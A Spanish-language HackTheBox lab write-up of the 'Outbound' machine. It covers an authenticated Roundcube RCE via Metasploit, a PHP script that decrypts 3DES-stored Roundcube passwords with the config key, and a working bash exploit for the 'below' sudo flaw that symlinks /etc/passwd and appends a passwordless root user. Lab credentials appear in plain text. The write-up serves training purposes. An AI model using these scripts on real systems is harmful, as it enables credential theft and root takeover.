+++ 
draft = false
date = 2025-11-25T23:44:00Z
title = "Outbound Machine - HackTheBox"
kind = "machine"
os = "Linux"
difficulty = "Easy"
description = "Writeup de Outbound (HTB, Easy): RCE autenticado en Roundcube 1.6.10 (CVE-2025-49113), descifrado 3DES de credenciales guardadas en MySQL y escalada con below vía sudo (CVE-2025-27591)."
slug = ""
authors = []
tags = ["Roundcube", "3DESdecrypt", "metasploit", "mysql", "below"]
categories = []
externalLink = ""
series = []
+++

# Credenciales de inicio

HacktheBox nos da las siguientes credenciales: `tyler / LhKL1o9Nm3X2`

<img alt="Captura de Outbound Machine: Credenciales de inicio" width="868" height="156" decoding="async" src="/images/Pasted image 20250826221217.png" style="width:100%; height:auto; display:block; margin:auto;">

# Enumeración Nmap
**Comando:**
```bash
nmap -p- --open -sS -vvv --min-rate 5000 -n -Pn 10.10.11.35 -oG allPorts
```

<img alt="Captura de Outbound Machine: Enumeración Nmap" width="429" height="87" loading="lazy" decoding="async" src="/images/Pasted image 20250826220753.png" style="width:100%; height:auto; display:block; margin:auto;">

Al realizar verificación de versiones de los puertos nos encontramos con el dominio
`mail.outbound.htb`

<img alt="Captura de Outbound Machine: Enumeración Nmap" width="814" height="95" loading="lazy" decoding="async" src="/images/Pasted image 20250826220852.png" style="width:100%; height:auto; display:block; margin:auto;">

El cual lo agregamos a nuestro /etc/hosts

<img alt="Captura de Outbound Machine: Enumeración Nmap" width="564" height="35" loading="lazy" decoding="async" src="/images/Pasted image 20250826220913.png" style="width:100%; height:auto; display:block; margin:auto;">

# Enumeración puerto HTTP 80

Entrando a la página web nos encontramos un login de #RoundcubeWebmail

<img alt="Captura de Outbound Machine: Enumeración puerto HTTP 80" width="424" height="349" loading="lazy" decoding="async" src="/images/Pasted image 20250826221103.png" style="width:100%; height:auto; display:block; margin:auto;">

Nos logueamos con las **Credenciales de inicio** y entramos a la página de webmail

<img alt="Captura de Outbound Machine: Enumeración puerto HTTP 80" width="1906" height="915" loading="lazy" decoding="async" src="/images/Pasted image 20250826223722.png" style="width:100%; height:auto; display:block; margin:auto;">

Buscando un poco encontramos la versión de Roundcube Webmail 1.6.10

<img alt="Captura de Outbound Machine: Enumeración puerto HTTP 80" width="597" height="218" loading="lazy" decoding="async" src="/images/Pasted image 20250826223801.png" style="width:100%; height:auto; display:block; margin:auto;">

La cual contiene  CVE-2025-49113 de RCE Authenticated

Para explotarlo utilizaremos metasploit

<img alt="Captura de Outbound Machine: Enumeración puerto HTTP 80" width="1895" height="407" loading="lazy" decoding="async" src="/images/Pasted image 20250826233100.png" style="width:100%; height:auto; display:block; margin:auto;">

Colocamos los siguiente parametros al exploit<img alt="Captura de Outbound Machine: Enumeración puerto HTTP 80" width="354" height="184" loading="lazy" decoding="async" src="/images/Pasted image 20250826233730.png" style="width:100%; height:auto; display:block; margin:auto;">

y corremos el exploit ganando acceso a la máquina

<img alt="Captura de Outbound Machine: Enumeración puerto HTTP 80" width="1224" height="388" loading="lazy" decoding="async" src="/images/Pasted image 20250826233825.png" style="width:100%; height:auto; display:block; margin:auto;">

# Consiguiendo consola

Para conseguir una consola fuera de metasploit primero usamos el comando shell, y luego ejecutamos una reverse shell en bash

<img alt="Captura de Outbound Machine: Consiguiendo consola" width="954" height="310" loading="lazy" decoding="async" src="/images/Pasted image 20250826234052.png" style="width:100%; height:auto; display:block; margin:auto;">

# Tratamiento tty

Aplicamos los siguientes comandos

```bash
script /dev/null -c bash
ctrl+z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 39 columns 157
```

# Movimiento lateral

Dentro de los archivos de configuración de roundcube, el archivo `/html/roundcube/config/config.inc.php` contiene dos contraseñas, la contraseña de la base de datos: `RCDBPass2025` y la llave de desencriptado `rcmail-!24ByteDESkey*Str`

<img alt="Captura de Outbound Machine: Movimiento lateral" width="977" height="141" loading="lazy" decoding="async" src="/images/Pasted image 20250826235041.png" style="width:100%; height:auto; display:block; margin:auto;">

Nos conectamos a la base de datos #mysql de forma local

```bash
mysql -u roundcube -h localhost -p
```

<img alt="Captura de Outbound Machine: Movimiento lateral" width="951" height="260" loading="lazy" decoding="async" src="/images/Pasted image 20250826235415.png" style="width:100%; height:auto; display:block; margin:auto;">

de la base de datos extraemos los datos que están en la tabla session, columna vars

<img alt="Captura de Outbound Machine: Movimiento lateral" width="1871" height="360" loading="lazy" decoding="async" src="/images/Pasted image 20250826235645.png" style="width:100%; height:auto; display:block; margin:auto;">

Al decodificarla en base64 tenemos la siguiente contraseña cifrada del usuario jacob

<img alt="Captura de Outbound Machine: Movimiento lateral" width="799" height="309" loading="lazy" decoding="async" src="/images/Pasted image 20250827001614.png" style="width:100%; height:auto; display:block; margin:auto;">

La cual podemos descifrar con la llave de desencriptado `rcmail-!24ByteDESkey*Str`
Para eso busqué como hacerlo encontrando un script en un foro que no funcionaba, pero pasandolo a chatgpt para que lo corrija

Teniendo el siguiente script #Roundcubedecryptscript

```php
<?php
function decrypt_3des_openssl($cipher_b64, $key) {
    $cipher_raw = base64_decode($cipher_b64);
 
    // En modo CBC, el IV está al principio del texto cifrado
    $iv = substr($cipher_raw, 0, 8);         // 3DES usa un IV de 8 bytes
    $cipher = substr($cipher_raw, 8);
 
    $decrypted = openssl_decrypt(
        $cipher,
        'des-ede3-cbc',   // 3DES modo CBC
        $key,
        OPENSSL_RAW_DATA,
        $iv
    );
 
    // El cifrado original agregaba un "canary byte" al final, lo quitamos
    return $decrypted;
}
 
// === Prueba ===
$cipher = 'L7Rv00A8TuwJAr67kITxxcSgnIk25Am/';
$key = 'rcmail-!24ByteDESkey*Str'; // Exactamente 24 caracteres (clave válida para 3DES)
 
$decrypted = decrypt_3des_openssl($cipher, $key);
echo "Texto descifrado: " . $decrypted;
?>
```

Al correrlo nos da la siguiente password

<img alt="Captura de Outbound Machine: Movimiento lateral" width="469" height="70" loading="lazy" decoding="async" src="/images/Pasted image 20250827003157.png" style="width:100%; height:auto; display:block; margin:auto;">

Utilizamos la contraseña para cambiarnos al usuario jacob

Dentro del usuario jacob vamos a su home, donde encontramos una carpeta de mail y vemos un correo en su INBOX el cual contiene una contraseña `gY4Wr3a1evp4`

<img alt="Captura de Outbound Machine: Movimiento lateral" width="922" height="450" loading="lazy" decoding="async" src="/images/Pasted image 20250827003558.png" style="width:100%; height:auto; display:block; margin:auto;">

esa la utilizaremos para conectarnos por ssh a jacob, debido a que actualmente nos encontramos en un contenedor

<img alt="Captura de Outbound Machine: Movimiento lateral" width="438" height="55" loading="lazy" decoding="async" src="/images/Pasted image 20250827003647.png" style="width:100%; height:auto; display:block; margin:auto;">

<img alt="Captura de Outbound Machine: Movimiento lateral" width="842" height="661" loading="lazy" decoding="async" src="/images/Pasted image 20250827003737.png" style="width:100%; height:auto; display:block; margin:auto;">

Obtenemos la flag de usuario no privilegiado

<img alt="Captura de Outbound Machine: Movimiento lateral" width="522" height="53" loading="lazy" decoding="async" src="/images/Pasted image 20250827004421.png" style="width:100%; height:auto; display:block; margin:auto;">

# Escalada de privilegios

#below 

Al ver los privilegios sudoers tenemos la capacidad de utilizar below con privilegios sudo

<img alt="Captura de Outbound Machine: Escalada de privilegios" width="1533" height="141" loading="lazy" decoding="async" src="/images/Pasted image 20250827003812.png" style="width:100%; height:auto; display:block; margin:auto;">

Buscando por "below privilege escalation" en google, nos da un CVE-2025-27591

<img alt="Captura de Outbound Machine: Escalada de privilegios" width="1077" height="346" loading="lazy" decoding="async" src="/images/Pasted image 20250827003920.png" style="width:100%; height:auto; display:block; margin:auto;">

Bajando un poco nos encontramos con un script de bash en github

<img alt="Captura de Outbound Machine: Escalada de privilegios" width="793" height="333" loading="lazy" decoding="async" src="/images/Pasted image 20250827004000.png" style="width:100%; height:auto; display:block; margin:auto;">

El cual explota la vulnerabilidad, pero tiene errores en su script, por tanto lo modificaré quedando finalmente así:

#belowprivilegescalationscript

```bash
#!/bin/bash
rm -f /var/log/below/error_root.log
ln -s /etc/passwd /var/log/below/error_root.log
export LOGS_DIRECTORY=/var/log/below
sudo /usr/bin/below snapshot --begin now 2>/dev/null || true
echo 'rkx::0:0:root:/root:/bin/bash' >> /var/log/below/error_root.log
su rkx
```

Al ejecutar nuestro script obtenemos acceso al usuario root

<img alt="Captura de Outbound Machine: Escalada de privilegios" width="829" height="99" loading="lazy" decoding="async" src="/images/Pasted image 20250827004527.png" style="width:100%; height:auto; display:block; margin:auto;">

y posteriormente leyendo el archivo `/root/root.txt` obtenemos la flag de root, pwneando la máquina

<img alt="Captura de Outbound Machine: Escalada de privilegios" width="554" height="48" loading="lazy" decoding="async" src="/images/Pasted image 20250827004545.png" style="width:100%; height:auto; display:block; margin:auto;">
